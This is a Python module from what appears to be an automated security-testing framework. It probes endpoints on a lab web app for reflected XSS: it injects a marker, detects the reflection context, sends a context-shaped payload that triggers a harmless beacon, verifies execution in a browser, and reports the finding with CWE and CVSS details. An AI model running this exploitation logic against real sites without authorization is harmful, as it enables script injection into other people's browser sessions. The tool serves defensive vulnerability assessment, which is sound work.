"""
M02-02 (part) — context-aware reflected XSS.

Method (the intelligent bit): inject a harmless MARKER first, use the context inspector
(M03-02) to learn WHERE it lands, then craft a payload shaped for that exact sink. Verify
with a real headless browser if Playwright is present, else with the static
execution-context verifier. Unverified reflections are dropped by the gate.
"""

from __future__ import annotations

from urllib.parse import urlencode

from ..agent.context_inspector import inspect, xss_payload_for, SinkContext
from ..verify.results import Candidate, VerificationResult
from ..verify.xss_verify import BrowserVerifier, StaticExecVerifier
from .base import AttackContext, AttackModule, token

# (endpoint path, query param) injection points on the lab app.
_XSS_POINTS = [("/search", "q"), ("/greet", "name")]


class XssModule(AttackModule):
    name = "web_xss"
    vectors = ("xss",)

    def run(self, ctx: AttackContext) -> list[Candidate]:
        candidates: list[Candidate] = []
        for path, param in _XSS_POINTS:
            cand = self._probe(ctx, path, param)
            if cand is not None:
                candidates.append(cand)
        return candidates

    def _probe(self, ctx: AttackContext, path: str, param: str) -> Candidate | None:
        base = ctx.base_url.rstrip("/")
        # 1) marker probe -> discover the context
        marker = token("mk")
        probe_url = f"{base}{path}?{urlencode({param: marker})}"
        r = ctx.transport.get(probe_url, stage="recon")
        reflections = inspect(r.text, marker)
        ctx.memory.note(f"XSS probe {path}?{param}: contexts="
                        f"{[rf.context.value for rf in reflections]}")
        ctx_kind = reflections[0].context if reflections else SinkContext.NOT_REFLECTED
        if ctx_kind == SinkContext.NOT_REFLECTED:
            return None

        # 2) craft a payload for that exact context, carrying a beacon
        beacon = token("bc")
        beacon_js = f"window.__redbeacon&&window.__redbeacon('{beacon}')"
        payload = xss_payload_for(ctx_kind, beacon_js)
        attack_url = f"{base}{path}?{urlencode({param: payload})}"
        r2 = ctx.transport.get(attack_url, stage="exploitation")

        # 3) verify (prefer real browser; fall back to static execution-context proof)
        if BrowserVerifier.available():
            vr: VerificationResult = BrowserVerifier().verify_url(attack_url, beacon)
            if not vr.proven:   # browser said no -> trust it, drop
                ctx.memory.mark_failed(payload)
                return None
        else:
            vr = StaticExecVerifier().verify(
                r2.text, beacon, f"GET {attack_url}", payload)
            if not vr.proven:
                ctx.memory.mark_failed(payload)
                return None

        return Candidate(
            vector="xss",
            asset_id=ctx.asset.asset_id,
            title=f"Reflected XSS in {path} ({ctx_kind.value}) via '{param}'",
            description=(
                f"User input in '{param}' is reflected into a {ctx_kind.value} sink without "
                f"output encoding, allowing arbitrary JavaScript execution in a victim's "
                f"browser session on {ctx.asset.hostname}."
            ),
            cwe="CWE-79",
            stride="tampering",
            mitre_attack_id="T1059.007",
            cvss_vector="CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N",
            cvss_score=6.1,
            severity="medium",
            poc=(
                f"Context: {ctx_kind.value}\n"
                f"Marker probe: GET {probe_url}\n"
                f"Exploit:      GET {attack_url}\n"
                f"Payload:      {payload}"
            ),
            verification=vr,
        )
